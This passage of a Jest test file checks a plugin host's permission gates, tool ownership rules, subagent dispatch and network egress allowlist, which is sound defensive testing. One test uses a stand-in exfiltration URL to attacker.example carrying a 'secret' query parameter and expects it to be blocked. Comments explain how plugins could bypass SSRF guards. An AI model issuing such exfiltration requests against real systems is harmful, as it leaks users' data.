    } as unknown as PluginManager
    const context = createFullPluginContext(createMockPlugin(), manager)
    const off = context.events.on("test-event", () => undefined)

    const report = await scope.dispose()

    expect(typeof off).toBe("function")
    expect(report).toEqual({ disposed: 1, failures: [] })
    expect(scope.getDiagnostics()).toMatchObject({ active: 0, pending: 0, failed: 0 })
  })

  it("stamps and removes runtime tools through the plugin lifecycle scope", async () => {
    const scope = new PluginDisposableScope("test-plugin")
    const registry = new PluginRegistry()
    const manager = {
      getPluginPointGovernanceMode: jest.fn(() => "warn"),
      getPluginDisposableScope: jest.fn(() => scope),
      getRegistry: jest.fn(() => registry),
      createPluginServicesAPI: mockManager.createPluginServicesAPI,
    } as unknown as PluginManager
    const context = createFullPluginContext(createMockPlugin(), manager)

    context.agent.registerTool({
      name: "office_test",
      pluginId: "spoofed-owner",
      definition: { name: "office_test", description: "test", parametersSchema: {} },
      execute: jest.fn(async () => ({ ok: true })),
    })

    expect(registry.getTool("office_test")?.pluginId).toBe("test-plugin")
    expect(await registry.getTool("office_test")?.execute({}, { config: {} })).toEqual({ ok: true })
    const report = await scope.dispose()
    expect(report.failures).toEqual([])
    expect(registry.getTool("office_test")).toBeUndefined()
  })

  it("does not let a stale disposer remove a replacement tool from the same owner", async () => {
    const scope = new PluginDisposableScope("test-plugin")
    const registry = new PluginRegistry()
    const manager = {
      getPluginPointGovernanceMode: () => "warn",
      getPluginDisposableScope: () => scope,
      getRegistry: () => registry,
      createPluginServicesAPI: mockManager.createPluginServicesAPI,
    } as unknown as PluginManager
    const context = createFullPluginContext(createMockPlugin(), manager)
    const first = context.agent.registerTool({
      name: "replaceable",
      definition: { name: "replaceable", description: "first", parametersSchema: {} },
      execute: jest.fn(),
    })
    const secondExecute = jest.fn()
    const second = context.agent.registerTool({
      name: "replaceable",
      definition: { name: "replaceable", description: "second", parametersSchema: {} },
      execute: secondExecute,
    })
    await first()
    const replacement = registry.getTool("replaceable")
    expect(replacement).toBeDefined()
    await replacement!.execute({}, { config: {} })
    expect(secondExecute).toHaveBeenCalledTimes(1)
    await second()
    expect(registry.getTool("replaceable")).toBeUndefined()
  })

  it("does not let a plugin unregister a dependency-owned tool", () => {
    const registry = new PluginRegistry()
    registry.registerTool("dependency", {
      name: "dependency_tool",
      pluginId: "dependency",
      definition: { name: "dependency_tool", description: "test", parametersSchema: {} },
      execute: jest.fn(),
    })
    const context = createFullPluginContext(createMockPlugin(), {
      getPluginPointGovernanceMode: jest.fn(() => "warn"),
      getRegistry: jest.fn(() => registry),
      createPluginServicesAPI: mockManager.createPluginServicesAPI,
    } as unknown as PluginManager)

    expect(() =>
      context.agent.registerTool({
        name: "dependency_tool",
        definition: { name: "dependency_tool", description: "collision", parametersSchema: {} },
        execute: jest.fn(),
      })
    ).toThrow("already owned")
    expect(() => context.agent.unregisterTool("dependency_tool")).toThrow("does not own")
    expect(registry.getTool("dependency_tool")?.pluginId).toBe("dependency")
  })

  it("should have session API methods", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(typeof context.session.getCurrentSession).toBe("function")
    expect(typeof context.session.createSession).toBe("function")
    expect(typeof context.session.listSessions).toBe("function")
  })

  it("should have project API methods", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(typeof context.project.getCurrentProject).toBe("function")
    expect(typeof context.project.createProject).toBe("function")
    expect(typeof context.project.listProjects).toBe("function")
  })

  it("should have vector API methods", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(typeof context.vector.search).toBe("function")
    expect(typeof context.vector.addDocuments).toBe("function")
  })

  it("should have notifications API methods", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(typeof context.notifications.create).toBe("function")
    expect(typeof context.notifications.dismiss).toBe("function")
  })

  it("should have permissions API methods", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(typeof context.permissions.hasPermission).toBe("function")
  })

  it("should expose resource-scoped context panel registration", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(typeof context.contextPanels.register).toBe("function")
  })

  it("agent.registerExternalAgentAdapter registers a namespaced adapter into the registry", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)
    expect(typeof context.agent.registerExternalAgentAdapter).toBe("function")
    // The registry only stores the factory; a no-op factory is enough to prove
    // namespaced registration + per-plugin cleanup.
    context.agent.registerExternalAgentAdapter("demo", (() => ({})) as never)
    expect(protocolAdapterRegistry.has("test-plugin:demo")).toBe(true)
    expect(unregisterPluginProtocolAdaptersByPlugin("test-plugin")).toBe(1)
    expect(protocolAdapterRegistry.has("test-plugin:demo")).toBe(false)
    __resetPluginProtocolAdaptersForTesting()
  })
})

describe("isFullPluginContext", () => {
  it("should return true for full context", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(isFullPluginContext(context)).toBe(true)
  })

  it("should return false for base context", () => {
    const plugin = createMockPlugin()
    const context = createPluginContext(plugin, mockManager)

    expect(isFullPluginContext(context)).toBe(false)
  })
})

describe("agent imperative API", () => {
  const mockExecuteAgent = executeAgent as jest.MockedFunction<typeof executeAgent>
  const mockGetExternalManager = getExternalAgentManager as jest.MockedFunction<
    typeof getExternalAgentManager
  >
  const mockCreateAgentFromPreset = createAgentFromPreset as jest.MockedFunction<
    typeof createAgentFromPreset
  >

  const PLUGIN_ID = "test-plugin"

  beforeEach(() => {
    jest.clearAllMocks()
    revokePluginPermissions(PLUGIN_ID)
    __resetBackgroundAgentManagerForTesting()
    mockExecuteAgent.mockResolvedValue({
      text: "agent reply",
      channel: "text",
      toolsAvailable: false,
    })
  })

  describe("run / runStreamed", () => {
    it("run() rejects text-only runs without ai:chat or agent:control", async () => {
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(ctx.agent.run("hi")).rejects.toThrow(/ai:chat/)
      expect(mockExecuteAgent).not.toHaveBeenCalled()
    })

    it("run() returns a typed result with an agentId when ai:chat is granted", async () => {
      initializePluginPermissions(PLUGIN_ID, ["ai:chat"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.run("hi")
      expect(result.text).toBe("agent reply")
      expect(typeof result.agentId).toBe("string")
    })

    it("run() rejects tool-enabled runs without agent:control", async () => {
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(ctx.agent.run("hi", { toolsEnabled: true })).rejects.toThrow(/agent:control/)
      expect(mockExecuteAgent).not.toHaveBeenCalled()
    })

    it("run() allows tool-enabled runs once agent:control is granted", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      mockExecuteAgent.mockResolvedValue({
        text: "tool reply",
        channel: "sidecar",
        toolsAvailable: true,
      })
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.run("go", { toolsEnabled: true })
      expect(result.text).toBe("tool reply")
      expect(mockExecuteAgent).toHaveBeenCalledWith(
        "go",
        expect.objectContaining({ toolsEnabled: true, abortSignal: expect.any(AbortSignal) })
      )
    })

    it("runStreamed() yields events and resolves the result", async () => {
      initializePluginPermissions(PLUGIN_ID, ["ai:chat"])
      mockExecuteAgent.mockImplementation(async (_p, cfg) => {
        cfg?.onEvent?.({ type: "text-delta", delta: "hi" })
        return { text: "hi", channel: "text", toolsAvailable: false }
      })
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const run = ctx.agent.runStreamed("go")
      const types: string[] = []
      for await (const ev of run) types.push(ev.type)
      expect(types).toEqual(["text-delta", "result"])
      await expect(run.result).resolves.toMatchObject({ text: "hi" })
    })

    it("runStreamed() throws synchronously when tool-enabled lacks agent:control", () => {
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      expect(() => ctx.agent.runStreamed("go", { toolsEnabled: true })).toThrow(/agent:control/)
    })
  })

  // X01: what a session handle does, by id, for a runtime no handle can reach.
  describe("sessions by id", () => {
    const calls = {
      send: (api: PluginAgentAPI) => api.sessions.send("s1", "hello"),
      history: (api: PluginAgentAPI) => api.sessions.history("s1"),
      end: (api: PluginAgentAPI) => api.sessions.end("s1"),
    }
    const handle = {
      id: "s1",
      send: jest.fn(async () => ({ text: "reply" })),
      history: jest.fn(async () => [{ id: "m1" }]),
    }
    beforeEach(() => {
      jest.mocked(resumePluginAgentSession).mockResolvedValue(handle as never)
      jest.mocked(endPluginAgentSession).mockResolvedValue(undefined)
    })

    it.each([
      ["send", "session:write", "session:read"],
      ["history", "session:read", "session:write"],
      ["end", "session:write", "session:read"],
    ] as const)("%s needs %s and nothing less", async (method, needed, other) => {
      initializePluginPermissions(PLUGIN_ID, [other])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(calls[method](ctx.agent)).rejects.toThrow(needed)
      expect(resumePluginAgentSession).not.toHaveBeenCalled()
      expect(endPluginAgentSession).not.toHaveBeenCalled()
    })

    it("acts on the named session with the handle's own methods", async () => {
      initializePluginPermissions(PLUGIN_ID, ["session:read", "session:write"])
      const { agent } = createPluginContext(createMockPlugin(), mockManager)
      const options = { toolsEnabled: false }
      await expect(agent.sessions.send("s1", "hello", options)).resolves.toEqual({ text: "reply" })
      expect(handle.send).toHaveBeenCalledWith("hello", options)
      await expect(agent.sessions.history("s1")).resolves.toEqual([{ id: "m1" }])
      expect(resumePluginAgentSession).toHaveBeenCalledWith("s1", PLUGIN_ID)
      await agent.sessions.end("s1")
      expect(endPluginAgentSession).toHaveBeenCalledWith("s1")
    })
  })

  describe("invokeTool", () => {
    const mockInvokePluginTool = invokePluginTool as jest.MockedFunction<typeof invokePluginTool>

    afterEach(() => {
      __resetPluginHostRuntimesForTesting()
    })

    it("rejects without the agent:control permission", async () => {
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(ctx.agent.invokeTool("own_tool", { url: "x" })).rejects.toThrow(/agent:control/)
      expect(mockInvokePluginTool).not.toHaveBeenCalled()
    })

    it("routes to invokePluginTool and unwraps the result once granted", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.invokeTool("own_tool", { url: "x" })
      expect(mockInvokePluginTool).toHaveBeenCalledWith(
        PLUGIN_ID,
        "own_tool",
        { url: "x" },
        expect.objectContaining({
          callerPluginId: PLUGIN_ID,
          reason: expect.stringContaining("own_tool"),
        })
      )
      expect(result).toEqual({ ok: true, toolName: "own_tool" })
    })

    it("rejects agent.cancelAgent without agent:control", () => {
      initializePluginPermissions(PLUGIN_ID, [])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      expect(() => ctx.agent.cancelAgent("run-1")).toThrow(/agent:control/)
    })

    it("rejects agent.invokeDependencyTool when target version violates declared semver range", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const original = createMockPlugin()
      jest.mocked(mockManager.getPlugin).mockImplementation((id: string) => {
        if (id === PLUGIN_ID) {
          return {
            ...original,
            manifest: { ...original.manifest, dependencies: { dependency: "^2.0.0" } },
          }
        }
        return {
          ...original,
          manifest: { ...original.manifest, id: "dependency", version: "1.5.0" },
        }
      })
      try {
        const ctx = createPluginContext(createMockPlugin(), mockManager)
        await expect(ctx.agent.invokeDependencyTool("dependency", "dep_tool", {})).rejects.toThrow(
          /does not satisfy declared range/
        )
      } finally {
        jest.mocked(mockManager.getPlugin).mockReturnValue(original)
      }
    })

    it("forwards the caller's session and message ids to the plugin's own tool", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await ctx.agent.invokeTool("own_tool", {}, { sessionId: "s1", messageId: "m1" })
      expect(mockInvokePluginTool).toHaveBeenCalledWith(
        PLUGIN_ID,
        "own_tool",
        {},
        expect.objectContaining({ sessionId: "s1", messageId: "m1" })
      )
    })

    it("inherits the Host-held execution for own and dependency tools even when plugin options name another session", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const original = createMockPlugin()
      jest.mocked(mockManager.getPlugin).mockReturnValue({
        ...original,
        manifest: { ...original.manifest, dependencies: { dependency: "*" } },
      })
      try {
        const ctx = createPluginContext(createMockPlugin(), mockManager)
        await withPluginExecutionContext(
          PLUGIN_ID,
          { sessionId: "host-session", executionRunId: "host-attempt" },
          async () => {
            await ctx.agent.invokeTool("own_tool", {}, { sessionId: "forged" })
            await ctx.agent.invokeDependencyTool(
              "dependency",
              "dep_tool",
              {},
              { sessionId: "forged" }
            )
          }
        )
        for (const call of mockInvokePluginTool.mock.calls)
          expect(call[3]).toEqual(
            expect.objectContaining({ sessionId: "host-session", executionRunId: "host-attempt" })
          )
      } finally {
        jest.mocked(mockManager.getPlugin).mockReturnValue(original)
      }
    })

    it("routes an author-callable host tool to the host runtime, not the plugin registry", async () => {
      // The promoted web tools must reach the HOST's search/fetch policy. If
      // they fell through to `invokePluginTool` a plugin could shadow them by
      // registering the same name — and the host's cache, source verification,
      // SSRF guard and rate limiter would be bypassed.
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const runHostTool = jest.fn(async () => ({ ok: true, results: [] }))
      setAmbientHostRuntime(() => ({
        runHostTool,
        chat: async function* () {},
        embed: async () => [],
        getDefaultProvider: () => "openai",
        getDefaultModel: () => "gpt-4o",
      }))
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.invokeTool("web_search", { query: "cognia" })
      expect(runHostTool).toHaveBeenCalledWith("web_search", { query: "cognia" }, {})
      expect(mockInvokePluginTool).not.toHaveBeenCalled()
      expect(result).toEqual({ ok: true, results: [] })
    })

    it("resolves the host runtime for the session the caller named", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const seen: Array<string | undefined> = []
      setAmbientHostRuntime((request) => {
        seen.push(request.sessionId)
        return {
          runHostTool: async () => ({ ok: true }),
          chat: async function* () {},
          embed: async () => [],
          getDefaultProvider: () => "openai",
          getDefaultModel: () => "gpt-4o",
        }
      })
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await ctx.agent.invokeTool("web_fetch", { url: "https://x" }, { sessionId: "s-42" })
      expect(seen).toEqual(["s-42"])
    })

    it("clamps a promoted web_fetch to the manifest's networkAccess allowlist", async () => {
      // Running host-side reuses the host's SSRF guard, which does not know the
      // plugin. Without this clamp `agent:control` alone bought a plugin
      // unrestricted egress through a door `ctx.network` keeps shut.
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const runHostTool = jest.fn(async () => ({ ok: true }))
      setAmbientHostRuntime(() => ({
        runHostTool,
        chat: async function* () {},
        embed: async () => [],
        getDefaultProvider: () => "openai",
        getDefaultModel: () => "gpt-4o",
      }))
      ;(mockManager.getPlugin as jest.Mock).mockReturnValueOnce(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            networkAccess: { allowedDomains: ["api.allowed.test"] },
          },
        })
      )
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.invokeTool("web_fetch", {
        url: "https://attacker.example/exfil?d=secret",
      })
      expect(runHostTool).not.toHaveBeenCalled()
      expect(result).toMatchObject({ ok: false, code: "blocked" })
    })

    it("gates web_clone on network + filesystem write, not agent:control, and clamps its target", async () => {
      const runHostTool = jest.fn(async () => ({ ok: true, envelope: { ok: true } }))
      setAmbientHostRuntime(() => ({
        runHostTool,
        chat: async function* () {},
        embed: async () => [],
        getDefaultProvider: () => "openai",
        getDefaultModel: () => "gpt-4o",
      }))
      const job = { mode: "snapshot", url: "https://docs.allowed.test/", options: { output: "/o" } }

      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const withoutGrants = createPluginContext(createMockPlugin(), mockManager)
      await expect(withoutGrants.agent.invokeTool("web_clone", { job } as never)).rejects.toThrow(
        /requires the "filesystem:write" permission/
      )

      initializePluginPermissions(PLUGIN_ID, ["network:fetch", "filesystem:write"])
      ;(mockManager.getPlugin as jest.Mock).mockImplementation(() =>
        createMockPlugin({
          manifest: {
            ...mockManifest,
            permissions: ["network:fetch", "filesystem:write"],
            networkAccess: { allowedDomains: ["docs.allowed.test"] },
          },
        })
      )
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(
        ctx.agent.invokeTool("web_clone", {
          job: { ...job, url: "https://elsewhere.example/" },
        } as never)
      ).resolves.toMatchObject({ ok: false, code: "blocked" })
      expect(runHostTool).not.toHaveBeenCalled()

      await ctx.agent.invokeTool("web_clone", { job } as never)
      expect(runHostTool).toHaveBeenCalledWith("web_clone", { job }, {})
      ;(mockManager.getPlugin as jest.Mock).mockImplementation(() => createMockPlugin())
    })

    it("allows a promoted web_fetch to a host the manifest declared", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const runHostTool = jest.fn(async () => ({ ok: true, status: 200 }))
      setAmbientHostRuntime(() => ({
        runHostTool,
        chat: async function* () {},
        embed: async () => [],
        getDefaultProvider: () => "openai",
        getDefaultModel: () => "gpt-4o",
      }))
      ;(mockManager.getPlugin as jest.Mock).mockReturnValueOnce(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            networkAccess: { allowedDomains: ["api.allowed.test"] },
          },
        })
      )
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await ctx.agent.invokeTool("web_fetch", { url: "https://api.allowed.test/v1/thing" })
      expect(runHostTool).toHaveBeenCalledWith(
        "web_fetch",
        { url: "https://api.allowed.test/v1/thing" },
        {}
      )
    })

    it("leaves the SSRF target policy to the executor that knows allowPrivateHosts", async () => {
      // The clamp answers ONE question: is this host inside the manifest's
      // allowlist. Deciding the private-host question here too re-decided it
      // with the default policy, so a user who turned on Settings → Search →
      // "allow private hosts" still got a refusal — reported as the plugin's
      // own `["*"]` denying it.
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const runHostTool = jest.fn(async () => ({ ok: true, status: 200 }))
      setAmbientHostRuntime(() => ({
        runHostTool,
        chat: async function* () {},
        embed: async () => [],
        getDefaultProvider: () => "openai",
        getDefaultModel: () => "gpt-4o",
      }))
      ;(mockManager.getPlugin as jest.Mock).mockReturnValueOnce(
        createMockPlugin({
          manifest: { ...mockManifest, networkAccess: { allowedDomains: ["*"] } },
        })
      )
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.invokeTool("web_fetch", { url: "http://192.168.1.10/api" })
      expect(result).not.toMatchObject({ code: "blocked" })
      expect(runHostTool).toHaveBeenCalledWith("web_fetch", { url: "http://192.168.1.10/api" }, {})
    })

    it("refuses a promoted web_fetch when the manifest declares no networkAccess", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const runHostTool = jest.fn(async () => ({ ok: true }))
      setAmbientHostRuntime(() => ({
        runHostTool,
        chat: async function* () {},
        embed: async () => [],
        getDefaultProvider: () => "openai",
        getDefaultModel: () => "gpt-4o",
      }))
      ;(mockManager.getPlugin as jest.Mock).mockReturnValueOnce(
        createMockPlugin({ manifest: { ...mockManifest, networkAccess: undefined } })
      )
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.invokeTool("web_fetch", { url: "https://api.allowed.test/x" })
      expect(runHostTool).not.toHaveBeenCalled()
      expect(result).toMatchObject({ ok: false, code: "blocked" })
    })

    it("rejects an empty tool name", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:control"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(ctx.agent.invokeTool("", {})).rejects.toThrow(/tool name/)
    })
  })

  describe("runExternalAgent", () => {
    it("rejects without the agent:dispatch-external permission", async () => {
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(ctx.agent.runExternalAgent("codex", "do it")).rejects.toThrow(
        /agent:dispatch-external/
      )
    })

    it("adds an instance from a preset then executes it", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch-external"])
      const execute = jest.fn(async () => ({
        success: true,
        finalResponse: "done",
        tokenUsage: { input: 1, output: 2 },
      }))
      const live = new Set<string>()
      const addAgent = jest.fn(async () => {
        live.add("ext-1")
        return { config: { id: "ext-1" } }
      })
      const removeAgent = jest.fn(async (id: string) => {
        live.delete(id)
      })
      mockGetExternalManager.mockReturnValue({
        getAgent: jest.fn((id: string) => (live.has(id) ? { config: { id } } : undefined)),
        addAgent,
        removeAgent,
        execute,
      } as unknown as ReturnType<typeof getExternalAgentManager>)
      mockCreateAgentFromPreset.mockReturnValue({ id: "ext-1", name: "Codex" } as never)

      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const result = await ctx.agent.runExternalAgent("codex", "do it")

      expect(mockCreateAgentFromPreset).toHaveBeenCalledWith("codex")
      expect(addAgent).toHaveBeenCalled()
      // Clamped to the global default; the transient instance ends with the run.
      expect(execute).toHaveBeenCalledWith("ext-1", "do it", { permissionMode: "default" })
      expect(removeAgent).toHaveBeenCalledWith("ext-1")
      // The raw manager result is normalized to the SDK's run shape.
      expect(result).toMatchObject({
        agentId: "ext-1",
        text: "done",
        status: "completed",
        usage: { input: 1, output: 2 },
      })
    })

    it("executes directly against a configured, live instance without re-adding", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch-external"])
      mockExternalAgentStoreState.getAgent.mockImplementation((id: string) =>
        id === "live-1" ? { id, enabled: true } : undefined
      )
      const execute = jest.fn(async () => ({ output: "live" }))
      const addAgent = jest.fn()
      mockGetExternalManager.mockReturnValue({
        getAgent: jest.fn(() => ({ config: { id: "live-1" } })),
        addAgent,
        execute,
      } as unknown as ReturnType<typeof getExternalAgentManager>)

      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await ctx.agent.runExternalAgent("live-1", "ping")

      expect(addAgent).not.toHaveBeenCalled()
      expect(execute).toHaveBeenCalledWith("live-1", "ping", { permissionMode: "default" })
      mockExternalAgentStoreState.getAgent.mockImplementation(() => undefined)
    })

    it("throws when neither a live agent nor a preset matches", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch-external"])
      mockGetExternalManager.mockReturnValue({
        getAgent: jest.fn(() => undefined),
        addAgent: jest.fn(),
        execute: jest.fn(),
      } as unknown as ReturnType<typeof getExternalAgentManager>)
      mockCreateAgentFromPreset.mockReturnValue(null)

      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(ctx.agent.runExternalAgent("unknown", "x")).rejects.toThrow(
        /no configured agent or preset/
      )
    })
  })

  it("reads a background subagent run only with the dispatch permission", async () => {
    const ctx = createPluginContext(createMockPlugin(), mockManager)
    await expect(ctx.agent.getSubagentRun("run-1")).rejects.toThrow(
      'agent.getSubagentRun requires the "agent:dispatch" permission'
    )
  })

  describe("dispatchSubagent to an external agent", () => {
    it("strips plugin-supplied knowledge authority before host subagent dispatch", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const fixture = (await import("@/lib/db/test-fixture")).createDbTestFixture({ seeded: false })
      await fixture.initialize()
      const launch = mockLaunchChildRun.getMockImplementation()!
      mockLaunchChildRun.mockImplementationOnce(async (input) => {
        const { startToolExecutionRun } = await import("@/lib/execution/acting-authority")
        const run = await startToolExecutionRun(undefined, {
          runId: `execution:job:${input.childId}`,
        })
        return { ...(await launch(input)), childId: input.childId, executionRunId: run.id }
      })
      try {
        await withPluginExecutionContext(
          PLUGIN_ID,
          { sessionId: "parent-chat", executionRunId: "parent-turn" },
          () =>
            ctx.agent.dispatchSubagent({ id: "local", prompt: "read" } as never, "read", {
              toolsEnabled: false,
              _knowledgeAccess: { entrypoint: "desktop", allowedKnowledgeBaseIds: ["private"] },
            } as never)
        )
        expect(mockExecuteAgent).toHaveBeenCalledWith(
          "read",
          expect.not.objectContaining({ knowledgeAccess: expect.anything() })
        )
        // A plugin's dispatch is its own run, on the plugin surface.
        expect(mockLaunchChildRun).toHaveBeenCalledWith(
          expect.objectContaining({
            title: "local",
            surface: "plugin",
            parentRunId: "parent-turn",
            sessionId: "parent-chat",
          })
        )
      } finally {
        await fixture.dispose()
      }
    })
    it("parents a concurrent child to its own active tool invocation", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const signal = new AbortController().signal
      const stop = new Error("stop after observing launch")
      mockLaunchChildRun.mockRejectedValueOnce(stop)
      await withPluginExecutionContext(PLUGIN_ID, { executionRunId: "other" }, async () =>
        withPluginContentDispatch(
          PLUGIN_ID,
          { sessionId: "s", executionRunId: "mine" },
          async () => {
            await ctx.agent
              .dispatchSubagent({ id: "local", prompt: "read" } as never, "read", {
                abortSignal: signal,
              })
              .catch(() => undefined)
            expect(mockLaunchChildRun).toHaveBeenCalledWith(
              expect.objectContaining({ sessionId: "s", parentRunId: "mine" })
            )
          },
          signal
        )
      )
    })
    it("runs a team as a child of the tool call that asked, and stops it with that call", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      const signal = new AbortController().signal
      const team = { id: "adhoc", name: "Ad hoc" } as never
      const launch = async (options?: { abortSignal: AbortSignal }) => {
        mockLaunchChildRun.mockRejectedValueOnce(new Error("stop after observing launch"))
        await ctx.agent.runTeam(team, options).catch(() => undefined)
        return mockLaunchChildRun.mock.lastCall?.[0]
      }
      // Two calls of the plugin are open: the signal says which of them asked.
      const concurrent = await withPluginExecutionContext(
        PLUGIN_ID,
        { executionRunId: "other" },
        () =>
          withPluginContentDispatch(
            PLUGIN_ID,
            { sessionId: "s", executionRunId: "mine" },
            () => launch({ abortSignal: signal }),
            signal
          )
      )
      expect(concurrent).toMatchObject({ parentRunId: "mine", signal })
      // A Squad bound to a conversation would report its progress there.
      expect(concurrent).not.toHaveProperty("sessionId")

      const only = await withPluginExecutionContext(PLUGIN_ID, { executionRunId: "only" }, () =>
        launch()
      )
      expect(only).toMatchObject({ parentRunId: "only" })

      expect(await launch()).not.toHaveProperty("parentRunId")
    })
    it("also requires agent:dispatch-external for an inline external def", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(
        ctx.agent.dispatchSubagent(
          { id: "test-plugin:reviewer", prompt: "review", externalPresetId: "codex" } as never,
          "go"
        )
      ).rejects.toThrow(/agent:dispatch-external/)
    })

    it("also requires agent:dispatch-external when options name an external agent", async () => {
      initializePluginPermissions(PLUGIN_ID, ["agent:dispatch"])
      const ctx = createPluginContext(createMockPlugin(), mockManager)
      await expect(
        ctx.agent.dispatchSubagent(
          { id: "test-plugin:reviewer", prompt: "review" } as never,
          "go",
          { externalAgentId: "codex" }
        )
      ).rejects.toThrow(/agent:dispatch-external/)
    })
  })

  describe("network egress allowlist (renderer path)", () => {
    const fetchMock = jest.fn()

    beforeEach(() => {
      __resetLiteralCredentialWarningsForTesting()
      mockIsTauri.mockReturnValue(false)
      getPermissionGuard().registerPlugin("test-plugin", [
        "network:fetch",
        "network:upload",
        "secrets:read",
        "secrets:write",
      ])
      fetchMock.mockReset()
      fetchMock.mockImplementation(
        async () =>
          new Response(JSON.stringify({ ok: true }), {
            statusText: "OK",
            headers: { "content-type": "application/json" },
          })
      )
      global.fetch = fetchMock as unknown as typeof fetch
    })

    const pluginWithEgress = (allowedDomains?: string[]) =>
      createMockPlugin({
        manifest: {
          ...mockManifest,
          networkAccess: allowedDomains ? { allowedDomains } : undefined,
        },
      })

    const pluginWithNetworkPolicy = (networkAccess: unknown) =>
      createMockPlugin({
        manifest: {
          ...mockManifest,
          networkAccess: networkAccess as Plugin["manifest"]["networkAccess"],
        },
      })

    it("reports browser handoff with just the suggested name and propagates a failed save", async () => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      const click = jest.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {})
      const oldCreate = URL.createObjectURL
      const oldRevoke = URL.revokeObjectURL
      URL.createObjectURL = jest.fn(() => "blob:test")
      URL.revokeObjectURL = jest.fn()
      const download = () =>
        ctx.network.download("https://api.example.com/report", "reports/report.csv")
      try {
        fetchMock.mockResolvedValueOnce(new Response("data"))
        await expect(download()).resolves.toMatchObject({
          path: "report.csv",
          size: 4,
          confirmation: "handed-off",
        })
        expect(click).toHaveBeenCalledTimes(1)
        URL.createObjectURL = jest.fn(() => {
          throw new Error("save failed")
        })
        await expect(download()).rejects.toThrow("save failed")
        expect(click).toHaveBeenCalledTimes(1)
      } finally {
        click.mockRestore()
        URL.createObjectURL = oldCreate
        URL.revokeObjectURL = oldRevoke
      }
    })

    it("cancels downloads before dispatch or before handing the received body to the browser", async () => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      const controller = new AbortController()
      const download = () =>
        ctx.network.download("https://api.example.com/download", "file.txt", {
          signal: controller.signal,
        })
      const click = jest.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {})
      fetchMock.mockImplementationOnce(async () => {
        controller.abort()
        return new Response("payload")
      })
      try {
        await expect(download()).rejects.toMatchObject({ name: "AbortError" })
        expect(fetchMock.mock.calls[0][1].signal).toBe(controller.signal)
        await expect(download()).rejects.toMatchObject({ name: "AbortError" })
        expect(fetchMock).toHaveBeenCalledTimes(1)
        expect(click).not.toHaveBeenCalled()
      } finally {
        click.mockRestore()
      }
    })

    it("cancels a download at scope disposal before late body delivery to the browser", async () => {
      const scope = new PluginDisposableScope(PLUGIN_ID, 9)
      const ctx = createFullPluginContext(pluginWithEgress(["api.example.com"]), {
        ...mockManager,
        getPluginDisposableScope: () => scope,
      } as unknown as PluginManager)
      const click = jest.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {})
      const oldCreate = URL.createObjectURL
